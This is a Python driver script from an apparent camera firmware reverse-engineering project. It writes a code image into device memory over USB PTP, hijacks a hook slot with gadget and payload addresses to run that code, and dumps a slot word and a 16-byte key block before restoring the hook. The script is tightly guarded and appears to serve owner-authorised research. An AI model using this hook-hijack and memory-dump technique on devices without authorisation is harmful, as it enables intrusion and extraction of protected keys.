#!/usr/bin/env python3
"""T-380 (XHF-616): the lever-identity dependent-read driver - FAIL-CLOSED.

One driver invocation = ONE sitting under ONE go string
(OWNER-GO-T380-IDENTITY, the proposed go string; pinned to the UNCHANGED
T-367 payload code/example SHAs and this driver commit). The session plan
covers TWO sittings (control, then lever) under one go; the driver is
invoked once per sitting with the same go string and a per-sitting log tag
(--sitting control|lever) that affects ONLY the log header and the output
filename (build/t380-<sitting>.bin). Nothing camera-facing differs between
sittings.

Each sitting runs TWO dependent one-shot read invocations: write the image
(code + declared table) via 0x1027 + readback-verify -> merged-gadget pop
-> payload pop -> capture output -> restore. The payload reads NOTHING
outside its declared table (descriptor full-word checked per entry; refusal
on mismatch). Round 1 is the static slot read: entry (0x40D65428, 4, ...)
-- the held-L1-map full-word descriptor check as always. Round 2 is the
dependent key-block read: P = round 1 captured slot word (the first 4 bytes
of the capture, little-endian); the entry is (P+0x60, 16, ...) built AFTER
round 1 capture and BEFORE any round-2 camera traffic (no image write, no
arm, no trigger is sent for round 2 until the entry is built). Table
construction is NULL-hardened (the T-367 R2 / T-371 crash class): if P is
0, not 4-aligned, or its L1 section is absent from the held map, the driver
REFUSES round 2 fail-closed with a readable diagnostic (rc INCONCLUSIVE,
nothing sent for round 2, the slot restored, the session closed cleanly) --
never a KeyError, never a crash, never a wild deref. The driver prints the
raw captured values (the slot word P and the 16 key-block bytes, whose byte
at +0x0C is [P+0x6C]); interpretation of those raw values (the source->key
table mapping) is offline work, not the driver.

    python3 -I scripts/disassembly/t367_read_driver.py --self-test
    python3 -I scripts/disassembly/t367_read_driver.py --dry-run --sitting control
    python3 -I scripts/disassembly/t367_read_driver.py --run --go OWNER-GO-T380-IDENTITY --sitting control
    python3 -I scripts/disassembly/t367_read_driver.py --run --go OWNER-GO-T380-IDENTITY --sitting lever
"""
from __future__ import annotations
import argparse, hashlib, importlib.util, json, os, struct, sys, time
HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
TOOL = os.path.join(REPO, "tools", "h12", "sidc-payload.py")
PAYLOAD_DIR = os.path.join(REPO, "build", "payloads")
SESSION_APPROVED = False
GO_REQUIRED = "OWNER-GO-T380-IDENTITY"  # T-380 lever-identity dependent read: the proposed go, pinned to the UNCHANGED payload code f0f7174b... + example 0efbf440... + this commit's driver (re-pin on any owner substitution, per the go-pinning rule)
SLOT_VA = 0x40D65428; KEY_OFF = 0x60; KEY_LEN = 16; KEY_BYTE_OFF = 0x6C
SITTINGS = ("control", "lever")  # per-sitting log tag: log header + output filename only, nothing camera-facing
TOOL_SHA = "5cc2c9b599256aa93c65bc50e3587faffae1132a6a37db01336ac8a4da8e2dc3"
REC_BASE = 0x40E4DF02; RECORD_HI = 0x400; ZP_HOOK_OFF = 0x124A; ZP_WORKER = 0x4005B8C4
MERGED_GADGET = 0x40002740; ZP_JPG = 0x3801
PLACE_OFF = 0x9FE; OUT_OFF = 0xBFE; INST_OFF = 0x100E
BUF_VA = 0x40E4EB00; BUF_OFF = BUF_VA - REC_BASE; COUNTER_SEED = 0x5A5A0000; OK = 0x2001
WRITE_SPANS = [(PLACE_OFF, PLACE_OFF + 336, "trampoline (unused this round, asserted)"),
               (OUT_OFF, OUT_OFF + 416, "output"), (INST_OFF, INST_OFF + 432, "read image (max, block-rounded 2026-12-08 per the T-368 delta: R9's padded image is exactly 432 B; the span limit was 428 and would refuse it)"),
               (ZP_HOOK_OFF, ZP_HOOK_OFF + 16, "hook")]
def _sha(b): return hashlib.sha256(b).hexdigest()
def _fail(msg, rc):
    print(f"T367 REFUSED/FAILED (fail-closed, rc {rc}): {msg}", flush=True); return rc
def _load_module():
    spec = importlib.util.spec_from_file_location("sidc_payload_mod", TOOL)
    mod = importlib.util.module_from_spec(spec); spec.loader.exec_module(mod); return mod
_L1MAP = json.loads(open(os.path.join(REPO, "research", "captures", "l1-map-complete.json")).read())
class TableConstructionRefused(ValueError):
    """Fail-closed refusal: no table entry is built from an unmapped VA.
    Raised instead of KeyError so a NULL/invalid VA is reported as a readable
    refusal before any camera traffic, never as a host-side crash.
    """
def desc_for(va):
    if not isinstance(va, int) or isinstance(va, bool) or va < 0 or va > 0xFFFFFFFF:
        raise TableConstructionRefused(f"REFUSED table construction: VA {va!r} is not a 32-bit integer VA; no table entry built (fail-closed, before any camera traffic)")
    if va == 0:
        raise TableConstructionRefused("REFUSED table construction: NULL VA 0x00000000 has no L1 section (section index 0x0 absent from the held map research/captures/l1-map-complete.json); no table entry built (fail-closed, before any camera traffic)")
    idx = (va >> 20) & 0xFFF
    key = hex(idx)
    if key not in _L1MAP:
        raise TableConstructionRefused(f"REFUSED table construction: VA 0x{va:08X} section index {key} absent from the held L1 map research/captures/l1-map-complete.json; no table entry built (fail-closed, before any camera traffic)")
    return int(_L1MAP[key])
def make_table(entries):
    """Pack the payload table (header + entries + terminator), validating every VA.
    Every entry VA must be mapped in the held L1 map and its stored descriptor
    must equal desc_for(VA) (full-word checked); otherwise raise
    TableConstructionRefused. A NULL/invalid/unmapped VA is a readable
    fail-closed refusal, never a KeyError.
    """
    if not entries:
        raise TableConstructionRefused("REFUSED table construction: no entries (fail-closed, before any camera traffic)")
    if len(entries) > 3:
        raise TableConstructionRefused(f"REFUSED table construction: {len(entries)} entries exceed the payload 3-entry maximum (fail-closed, before any camera traffic)")
    total = 0
    for b, l, d in entries:
        expected = desc_for(b)
        if not isinstance(l, int) or isinstance(l, bool) or l <= 0:
            raise TableConstructionRefused(f"REFUSED table construction: entry VA 0x{b:08X} has invalid length {l!r} (fail-closed, before any camera traffic)")
        if not isinstance(d, int) or isinstance(d, bool) or expected != d:
            raise TableConstructionRefused(f"REFUSED table construction: descriptor mismatch for VA 0x{b:08X} (stored {d!r} != held 0x{expected:08X}); no table entry built (fail-closed, before any camera traffic)")
        total += l
    if total > 352:
        raise TableConstructionRefused(f"REFUSED table construction: {total}B exceeds the 352B per-round budget (fail-closed, before any camera traffic)")
    table = struct.pack("<3I", 0x52475431, len(entries), total)
    for b, l, d in entries: table += struct.pack("<3I", b, l, d)
    table += struct.pack("<3I", 0, 0, 0)
    return table, total
def make_image(code, table, table_va):
    """Pack code + gap + table at table_va and pad to a 16-B multiple.
    Refuses fail-closed if table_va overlaps the code or is not a 32-bit VA.
    """
    if not isinstance(table_va, int) or isinstance(table_va, bool) or table_va < 0 or table_va > 0xFFFFFFFF:
        raise TableConstructionRefused(f"REFUSED image construction: table_va {table_va!r} is not a 32-bit integer VA (fail-closed, before any camera traffic)")
    gap = table_va - 0x40E4EF10 - len(code)
    if gap < 0:
        raise TableConstructionRefused(f"REFUSED image construction: table_va 0x{table_va:08X} overlaps the code (gap {gap}) (fail-closed, before any camera traffic)")
    img = bytes(code) + b"\x00" * gap + bytes(table)
    img += b"\x00" * ((-len(img)) % 16)
    return img
def parse_slot_word(data):
    """Round-1 capture -> P: the first 4 bytes, little-endian (refuses if short)."""
    if data is None or len(data) < 4:
        raise TableConstructionRefused("REFUSED dependent table construction: round-1 capture is missing or shorter than 4B, so no slot word P can be read (fail-closed, before any camera traffic)")
    return struct.unpack("<I", bytes(data[:4]))[0]
def dependent_entry(p):
    """Round-2 entry from the runtime slot word P: (P+0x60, 16, desc_for(P+0x60)).

    P is validated before any deref is even declared: NULL, non-integer, not
    4-aligned, out of 32-bit range, a section absent from the held L1 map
    (for P or for P+0x60), a 16-B block that would run past 2**32 or cross a
    1-MB L1 section boundary all raise TableConstructionRefused (fail-closed,
    before any camera traffic) -- never a KeyError, never a wild deref.
    P+0x60 keeps P 4-alignment, so the key-block base is 4-aligned whenever
    P is. The key byte [P+0x6C] is block offset 0x0C.
    """
    if not isinstance(p, int) or isinstance(p, bool) or p < 0 or p > 0xFFFFFFFF:
        raise TableConstructionRefused(f"REFUSED dependent table construction: slot word P {p!r} is not a 32-bit integer VA; no round-2 entry built (fail-closed, before any camera traffic)")
    if p == 0:
        raise TableConstructionRefused("REFUSED dependent table construction: NULL slot word P 0x00000000; no round-2 entry built (fail-closed, before any camera traffic)")
    if p % 4 != 0:
        raise TableConstructionRefused(f"REFUSED dependent table construction: slot word P 0x{p:08X} is not 4-aligned; no round-2 entry built (fail-closed, before any camera traffic)")
    desc_for(p)  # P own L1 section must be present in the held map (raises if absent)
    va = p + KEY_OFF
    if va > 0xFFFFFFFF or va + KEY_LEN > 0x100000000:
        raise TableConstructionRefused(f"REFUSED dependent table construction: key-block VA 0x{va:08X} (P+0x60) runs past the 32-bit address space; no round-2 entry built (fail-closed, before any camera traffic)")
    if (va >> 20) != ((va + KEY_LEN - 1) >> 20):
        raise TableConstructionRefused(f"REFUSED dependent table construction: key block [0x{va:08X}, +{KEY_LEN}) crosses a 1-MB L1 section boundary; no round-2 entry built (fail-closed, before any camera traffic)")
    return (va, KEY_LEN, desc_for(va))
def sitting_output_path(sitting):
    """build/t380-<sitting>.bin for a valid sitting tag; refuses otherwise."""
    if sitting not in SITTINGS:
        raise ValueError(f"REFUSED sitting tag {sitting!r}: must be one of {SITTINGS} (log header + output filename only; fail-closed, before any camera traffic)")
    return os.path.join(REPO, "build", f"t380-{sitting}.bin")
def sitting_provenance_path(sitting):
    """build/t380-<sitting>-provenance.json for a valid sitting tag."""
    if sitting not in SITTINGS:
        raise ValueError(f"REFUSED sitting tag {sitting!r}: must be one of {SITTINGS} (log header + output filename only; fail-closed, before any camera traffic)")
    return os.path.join(REPO, "build", f"t380-{sitting}-provenance.json")
def split_ranges():
    """T-380 dependent rounds -> [round-1 entry list, None].

    Round 1 is static: the slot read (SLOT_VA, 4). Round 2 is a None
    placeholder: its entry is built from round 1 captured slot word P
    (dependent_entry) after round 1 capture, before any round-2 camera
    traffic -- it cannot be built here, before the capture exists.
    """
    return [[(SLOT_VA, 4, desc_for(SLOT_VA))], None]
def self_test() -> int:
    self_test_total = [0]
    fails = [0]
    def chk(name, ok):
        self_test_total[0] += 1
        print(("PASS " if ok else "FAIL ") + name)
        if not ok: fails[0] += 1
    chk("tool hash", _sha(open(TOOL, "rb").read()) == TOOL_SHA)
    chk("go string", GO_REQUIRED == "OWNER-GO-T380-IDENTITY")
    chk("offsets above no-write zone", all(o >= RECORD_HI for o in (PLACE_OFF, OUT_OFF, INST_OFF, ZP_HOOK_OFF, BUF_OFF)))
    chk("spans within window", all(lo >= RECORD_HI and hi <= 0x10000 for lo, hi, _ in WRITE_SPANS))
    rounds = split_ranges()
    chk("round count 2 (dependent: R1 static + R2 None placeholder)", len(rounds) == 2)
    chk("R1 static slot entry exact (0x40D65428, 4)", rounds[0] == [(SLOT_VA, 4, desc_for(SLOT_VA))] and SLOT_VA == 0x40D65428)
    chk("R2 is the dependent placeholder (built from R1 capture, not here)", rounds[1] is None)
    chk("descriptor for slot VA from held L1 map (Normal 0x40D15406)", desc_for(SLOT_VA) == 0x40D15406)
    chk("every static round <=3 entries and <=352B", all(len(r) <= 3 and sum(l for _, l, _ in r) <= 352 for r in rounds if r))
    def _refuses_cleanly(fn, *args):
        try:
            fn(*args)
        except TableConstructionRefused as e:
            msg = str(e)
            return "REFUSED" in msg and "fail-closed" in msg and "before any camera traffic" in msg and len(msg) > 40
        except KeyError:
            return False
        except Exception:
            return False
        return False
    chk("desc_for(NULL 0x0) refuses fail-closed (never KeyError)", _refuses_cleanly(desc_for, 0))
    chk("desc_for(unmapped VA 0x20000000) refuses fail-closed (never KeyError)", _refuses_cleanly(desc_for, 0x20000000))
    chk("make_table refuses NULL entry fail-closed (never KeyError)", _refuses_cleanly(make_table, [(0, 4, 0)]))
    chk("parse_slot_word reads the first 4 bytes little-endian", parse_slot_word(struct.pack("<I", 0x40E10000)) == 0x40E10000)
    chk("dependent_entry P+0x60 arithmetic (0x40E10000 -> 0x40E10060, 16B)", dependent_entry(0x40E10000) == (0x40E10060, 16, desc_for(0x40E10060)))
    chk("dependent_entry key byte is block offset 0x0C ([P+0x6C] in [P+0x60,16))", KEY_OFF == 0x60 and KEY_LEN == 16 and KEY_BYTE_OFF - KEY_OFF == 0x0C)
    chk("dependent_entry(NULL P) refuses fail-closed (never KeyError)", _refuses_cleanly(dependent_entry, 0))
    chk("dependent_entry(unmapped P 0x20000000, section absent) refuses fail-closed", _refuses_cleanly(dependent_entry, 0x20000000))
    chk("dependent_entry(aligned P with absent section 0x20000004) refuses fail-closed", _refuses_cleanly(dependent_entry, 0x20000004))
    chk("dependent_entry(misaligned P 0x40E10001, mapped section) refuses fail-closed", _refuses_cleanly(dependent_entry, 0x40E10001))
    chk("dependent_entry(block crossing a section boundary) refuses fail-closed", _refuses_cleanly(dependent_entry, 0x40EFFF98))
    chk("sitting tags are control|lever", SITTINGS == ("control", "lever"))
    chk("sitting output paths build/t380-<sitting>.bin", sitting_output_path("control").endswith(os.path.join("build", "t380-control.bin")) and sitting_output_path("lever").endswith(os.path.join("build", "t380-lever.bin")))
    def _bad_sitting_refuses():
        try:
            sitting_output_path("bogus")
        except ValueError as e:
            return "REFUSED" in str(e) and "fail-closed" in str(e)
        except KeyError:
            return False
        return False
    chk("invalid sitting tag refuses fail-closed (never KeyError)", _bad_sitting_refuses())
    man = json.loads(open(os.path.join(PAYLOAD_DIR, "t367_manifest.json")).read())
    code = open(os.path.join(PAYLOAD_DIR, "t367_read_code.bin"), "rb").read()
    chk("code SHA pinned", _sha(code) == man["code_sha"] and len(code) == man["code_len"])
    chk("image lengths are 16B multiples (wr_blocks class)", man["example_len"] % 16 == 0)
    chk("image fits block-rounded span", man["example_len"] <= 432)
    table, total = make_table(rounds[0])
    chk("R1 table 36B (12 + 1*12 + 12) and total 4B", len(table) == 36 and total == 4)
    chk("R1 table terminator is zero word", table[24:] == b"\x00" * 12)
    table2, total2 = make_table([dependent_entry(0x40E10000)])
    chk("R2 table 36B (12 + 1*12 + 12) and total 16B", len(table2) == 36 and total2 == 16)
    chk("R2 table terminator is zero word", table2[24:] == b"\x00" * 12)
    TABLE_VA = int(man["table_va"], 16)
    chk("code tail == table_va (no gap/overlap, table @ 0x40e4f068)", TABLE_VA == 0x40E4EF10 + len(code) and len(code) == 344)
    img = make_image(code, table, TABLE_VA)
    chk("R1 image 384B (344 code + 36 table = 380, pad -> 384)", len(img) == 384)
    img2 = make_image(code, table2, TABLE_VA)
    chk("R2 image 384B (344 code + 36 table = 380, pad -> 384)", len(img2) == 384)
    chk("both round images are 16B multiples and <=432 span", len(img) % 16 == 0 and len(img) <= 432 and len(img2) % 16 == 0 and len(img2) <= 432)
    chk("image layout: code prefix + table at table_va", img[:len(code)] == bytes(code) and img[TABLE_VA - 0x40E4EF10:TABLE_VA - 0x40E4EF10 + len(table)] == table)
    chk("R2 image layout: code prefix + dependent table at table_va", img2[:len(code)] == bytes(code) and img2[TABLE_VA - 0x40E4EF10:TABLE_VA - 0x40E4EF10 + len(table2)] == table2)
    print(f"self-test: {self_test_total[0] - fails[0]}/{self_test_total[0]} pass")
    return 0 if fails[0] == 0 else 1
def dry_run(sitting=None) -> int:
    tag = sitting if sitting in SITTINGS else "control|lever"
    print(f"DRY (T-380 sitting={tag}): 1 sitting = 2 dependent invocations (R1 static slot read + R2 dependent key-block read)")
    print("     per sitting: reconnect -> .brn guard -> R1 -> R2 (dependent) -> capture both -> restore+verify -> close")
    print("     R1: entry (0x40D65428, 4, desc_for(0x40D65428)); image 384B (344 code + 36 table @ table_va 0x40e4f068)")
    print("     R2: P = R1 captured slot word (first 4B LE); entry (P+0x60, 16, desc_for(P+0x60)); image 384B (same shape)")
    print("     R2 construction is after R1 capture, before any R2 camera traffic; NULL/misaligned/unmapped P refuses fail-closed (rc INCONCLUSIVE, nothing sent for R2, slot restored, session closed cleanly)")
    print("     the driver prints the raw slot word P and the 16 key-block bytes (key byte at block +0x0C = [P+0x6C]); interpretation is offline")
    print("     the --sitting tag affects only this log header and build/t380-<sitting>.bin; nothing camera-facing differs between sittings")
    print("     table construction is NULL-hardened: desc_for refuses fail-closed before any camera traffic if a VA L1 section is absent (never KeyError)")
    return 0
def main() -> int:
    global SESSION_APPROVED
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--run", action="store_true"); ap.add_argument("--go", default="")
    ap.add_argument("--sitting", default=None, help="per-sitting log tag: control|lever (log header + output filename only)")
    ap.add_argument("--self-test", action="store_true"); ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()
    if args.self_test: return self_test()
    if args.dry_run: return dry_run(args.sitting)
    if not args.run:
        print(__doc__); print("PLAN ONLY - no live run."); return 0
    if args.go != GO_REQUIRED: return _fail("--go does not match the snapshot go string; nothing sent", 2)
    if args.sitting not in SITTINGS:
        return _fail(f"--sitting must be one of {SITTINGS} (log tag + output filename only); nothing sent", 2)
    print(f"T380 sitting={args.sitting} (log tag only; nothing camera-facing differs between sittings)")
    mod = _load_module()
    if _sha(open(TOOL, "rb").read()) != TOOL_SHA: return _fail("tool hash mismatch; nothing sent", 2)
    man = json.loads(open(os.path.join(PAYLOAD_DIR, "t367_manifest.json")).read())
    code = open(os.path.join(PAYLOAD_DIR, "t367_read_code.bin"), "rb").read()
    if _sha(code) != man["code_sha"]: return _fail("read code SHA pin mismatch; nothing sent", 2)
    TABLE_VA = int(man["table_va"], 16)
    # Build round 1 BEFORE any camera traffic: a NULL/unmapped VA must refuse
    # here, host-side, never as a KeyError crash after reconnect. Round 2 is
    # NOT built here -- its entry depends on round 1 captured slot word and is
    # built after that capture, before any round-2 camera traffic.
    try:
        rounds = split_ranges()
    except TableConstructionRefused as e:
        return _fail(f"table construction refused before any camera traffic (nothing sent): {e}", 2)
    if len(rounds) != 2 or rounds[1] is not None:
        return _fail(f"expected 2 dependent rounds (R1 static + R2 placeholder), got {len(rounds)}; nothing sent", 2)
    try:
        make_table(rounds[0])
    except TableConstructionRefused as e:
        return _fail(f"table construction refused before any camera traffic (nothing sent): {e}", 2)
    writer = mod._load_writer()
    link = mod.Link(factory=writer.PtpUsb, port_reset=mod._usb_port_reset, log_fn=print)
    SESSION_APPROVED = True
    ZP_OFF = mod.ZP_HOOK_OFF; io = mod._ZpLinkIO(link)
    def rd(off):
        code_, params = link.read16(off)
        if code_ != OK or params is None or len(params) < 5: return None
        return [int(w) & 0xFFFFFFFF for w in params[1:5]]
    def wr(off, words):
        if off < RECORD_HI or off + 4*len(words) > 0x10000: raise RuntimeError(f"refusing write off {off:#x}")
        if not any(lo <= off and off + 4*len(words) <= hi for lo, hi, _ in WRITE_SPANS):
            raise RuntimeError(f"refusing write off {off:#x} outside cited spans")
        code_, _ = link.write16(off, list(words)); return code_ == OK
    def wr_blocks(off, data):
        if len(data) % 16: raise RuntimeError("image length not multiple of 16")
        for i in range(len(data)//16):
            words = list(struct.unpack("<4I", data[16*i:16*i+16]))
            if not wr(off+16*i, words) or rd(off+16*i) != words: return False
        return True
    def read_data(nbytes):
        out = b""
        for i in range((nbytes+15)//16):
            blk = rd(BUF_OFF + 0x40 + 16*i)
            if blk is None: return None
            out += struct.pack("<4I", *blk)
        return out[:nbytes]
    guarded_at = [None]
    def guard(): return mod.brn_guard(io, print)
    def arm(target, expect0):
        if guarded_at[0] is not None and io.generation() != guarded_at[0]:
            if expect0 != ZP_WORKER:
                print("BRN GUARD: reconnect with slot armed -> restoring"); mod._zp_restore(io, print); return False
            if not guard(): print("BRN GUARD: refused after reconnect"); return False
            guarded_at[0] = io.generation()
        blk = rd(ZP_OFF)
        if blk is None: return False
        if io.generation() != guarded_at[0]: print("BRN GUARD: reconnect during arm read"); return False
        if blk[0] != expect0 or blk[1] != 0 or blk[2] != 0: print(f"slot baseline unexpected {[hex(w) for w in blk]}"); return False
        words = [target, blk[1], blk[2], blk[3]]
        if not wr(ZP_OFF, words) or rd(ZP_OFF) != words: print(f"ARM {target:#x} FAIL"); return False
        if io.generation() != guarded_at[0]:
            print("BRN GUARD: reconnect during arm write -> restore + stop"); mod._zp_restore(io, print); return False
        return True
    def jpg_handle():
        code_, _p, data = io.cmd_data(0x1007, [0x00010001, 0x3800, 0]); handles = []
        if code_ == OK: handles, _how = mod._go_parse_handles(data)
        if not handles:
            code_, _p, data = io.cmd_data(0x1007, [0x00010001, 0, 0])
            if code_ != OK: return None
            handles, _how = mod._go_parse_handles(data)
        for cand in sorted(handles):
            code_, _p, odata = io.cmd_data(0x1008, [cand])
            if code_ == OK and len(odata) >= 6 and struct.unpack("<H", odata[4:6])[0] == ZP_JPG: return cand
        return None
    def restore_and_verify():
        ok, back = mod._zp_restore(io, print)
        print("RESTORE+VERIFY: " + ("PASS" if ok else "FAIL")); return ok
    snap_path = sitting_output_path(args.sitting)
    prov_path = sitting_provenance_path(args.sitting)
    prov = {"sitting": args.sitting, "rounds": [], "ranges": []}
    captures = []
    try:
        link.reconnect(f"the T-380 lever-identity sitting={args.sitting}: open a session")
        guarded_at[0] = io.generation()
        if not guard(): return _fail("the .brn guard refused; nothing written", 1)
        chosen = jpg_handle()
        if chosen is None: return _fail("no JPG handle", 3)
        snap = open(snap_path, "wb")
        for ri, entries in enumerate(rounds, 1):
            if entries is None:
                # R2 (dependent): build the key-block entry from round 1
                # captured slot word P -- AFTER round 1 capture, BEFORE any
                # round-2 camera traffic (nothing is written/armed/triggered
                # for round 2 until this construction succeeds).
                if len(captures) < 1:
                    restore_and_verify()
                    try: snap.close()
                    except Exception: pass
                    json.dump(prov, open(prov_path, "w"), indent=1)
                    print("R2 REFUSED (INCONCLUSIVE, fail-closed): no round-1 capture to build the dependent entry from; nothing sent for round 2; slot restored, session closed cleanly")
                    return 3
                p = None
                try:
                    p = parse_slot_word(captures[0])
                    entries = [dependent_entry(p)]
                except TableConstructionRefused as e:
                    print(f"R2 REFUSED (INCONCLUSIVE, fail-closed): {e}")
                    print("R2: slot word P = " + (f"0x{p:08X}" if p is not None else "unreadable") + "; nothing sent for round 2 (no image write, no arm, no trigger)")
                    restore_and_verify()
                    try: snap.close()
                    except Exception: pass
                    json.dump(prov, open(prov_path, "w"), indent=1)
                    print(f"SNAPSHOT INCONCLUSIVE: 1/2 rounds captured, snapshot at {snap_path}")
                    return 3
                print(f"R2: slot word P from R1 capture = 0x{p:08X} (raw R1 bytes {captures[0].hex()})")
                print(f"R2: dependent key-block entry [0x{entries[0][0]:08X}, +{KEY_LEN}) desc 0x{entries[0][2]:08X} (= P+0x60)")
            # Table/image construction is NULL-hardened (make_table ->
            # desc_for): an unmapped VA refuses here, host-side, before any
            # write for this round (never KeyError).
            try:
                table, total = make_table(entries)
                img = make_image(code, table, TABLE_VA)
            except TableConstructionRefused as e:
                return _fail(f"R{ri} table construction refused before any write: {e}", 2)
            if len(img) > 432: return _fail(f"R{ri} image {len(img)}B exceeds span", 2)  # T-368 delta: the proven span is 432 B (the block-rounded end)
            if not wr_blocks(INST_OFF, img): return _fail(f"R{ri} image write failed", 3)
            print(f"R{ri}: wrote image {len(img)}B (entries {len(entries)}, {total}B) + readback PASS")
            code_, _p, _d = io.cmd_data(0x1008, [chosen])
            if code_ != OK: return _fail(f"R{ri} warm-up -> {code_:#06x}", 3)
            if not arm(MERGED_GADGET, ZP_WORKER): return _fail(f"R{ri} gadget arm failed", 1)
            code_, _p, _d = io.cmd_data(0x1008, [chosen])
            if code_ != OK: restore_and_verify(); return _fail(f"R{ri} gadget trigger -> {code_:#06x}", 3)
            if not restore_and_verify(): return _fail(f"R{ri} gadget restore failed", 1)
            blk = rd(BUF_OFF + 0x20)
            if blk is None: return _fail(f"R{ri} counter read failed", 3)
            # Seed the counter AND CLEAR the status/count words (+0x24/+0x28/+0x2C): the
            # payload writes status=1 LAST on this round's own success path and never reads
            # these words, so clearing them is inert to the payload while making a stale
            # prior-round success block unrepresentable.
            seeded = [COUNTER_SEED, 0, 0, 0]
            if not wr(BUF_OFF + 0x20, seeded) or rd(BUF_OFF + 0x20) != seeded: return _fail(f"R{ri} seed failed", 3)
            if not arm(0x40E4EF10, ZP_WORKER): return _fail(f"R{ri} payload arm failed", 1)
            code_, _p, _d = io.cmd_data(0x1008, [chosen])
            if code_ != OK: restore_and_verify(); return _fail(f"R{ri} payload trigger -> {code_:#06x}", 3)
            # The payload's status is at [0x40E4EB00 + 0x24] = the word at BUF_OFF + 0x24,
            # which is word index 1 of the 16-B block at BUF_OFF + 0x20.
            # (The driver was previously reading BUF_OFF's block and indexing [3] — the WRONG
            # address, reading untouched memory; the payload writes its layout at +0x18..+0x38.)
            _st_blk = rd(BUF_OFF + 0x20)
            _ctr = _st_blk[0] if _st_blk is not None else None
            _status = _st_blk[1] if _st_blk is not None else None
            _count = _st_blk[2] if _st_blk is not None else None
            # Acceptance requires ALL of: the payload entered this round (the counter
            # advanced past the seed), the success status, and the payload's own byte
            # count == the declared total. The status word was cleared at seed time, so
            # a stale prior-round success cannot read as fresh.
            if _status != 1 or _ctr == COUNTER_SEED or _count != total:
                restore_and_verify()
                _st = "unreadable" if _status is None else f"{_status:#x}"
                _c = "?" if _ctr is None else f"{_ctr:#x}"
                _n = "?" if _count is None else f"{_count:#x}"
                print(f"R{ri} REFUSED/STALE (status {_st}, counter {_c}, count {_n}) - stopping (INCONCLUSIVE)")
                if _st_blk is not None:
                    print(f"  R{ri} block@+0x20: {[f'{w:#010x}' for w in _st_blk]}")
                return 3
            data = read_data(total)
            if data is None: restore_and_verify(); return _fail(f"R{ri} capture failed", 3)
            snap.write(data); snap.flush(); captures.append(data)
            if not restore_and_verify(): return _fail(f"R{ri} restore failed", 1)
            prov["rounds"].append({"round": ri, "entries": [[hex(b), l, hex(d)] for b, l, d in entries], "status": 1, "sha": _sha(data)})
            print(f"R{ri}: CAPTURED {total}B status=1 sha={_sha(data)[:16]}...")
            if ri == 1:
                print(f"R1: slot word P (raw {total}B) = {data.hex()} -> P = 0x{parse_slot_word(data):08X}")
            if ri == 2:
                print(f"R2: key block (raw {total}B) = {data.hex()}")
                print(f"R2: key byte at [P+0x6C] (block +0x0C) = 0x{data[KEY_BYTE_OFF - KEY_OFF]:02X} (raw, uninterpreted)")
        snap.close()
        json.dump(prov, open(prov_path, "w"), indent=1)
        print(f"SNAPSHOT COMPLETE (sitting={args.sitting}): {prov['rounds'].__len__()} rounds, snapshot at {snap_path}")
        print("REMINDER: power-cycle to clear. Nothing stays armed (hook restored each round).")
        return 0
    finally:
        SESSION_APPROVED = False
        try: link.close()
        except Exception: pass

if __name__ == "__main__":
    sys.exit(main())
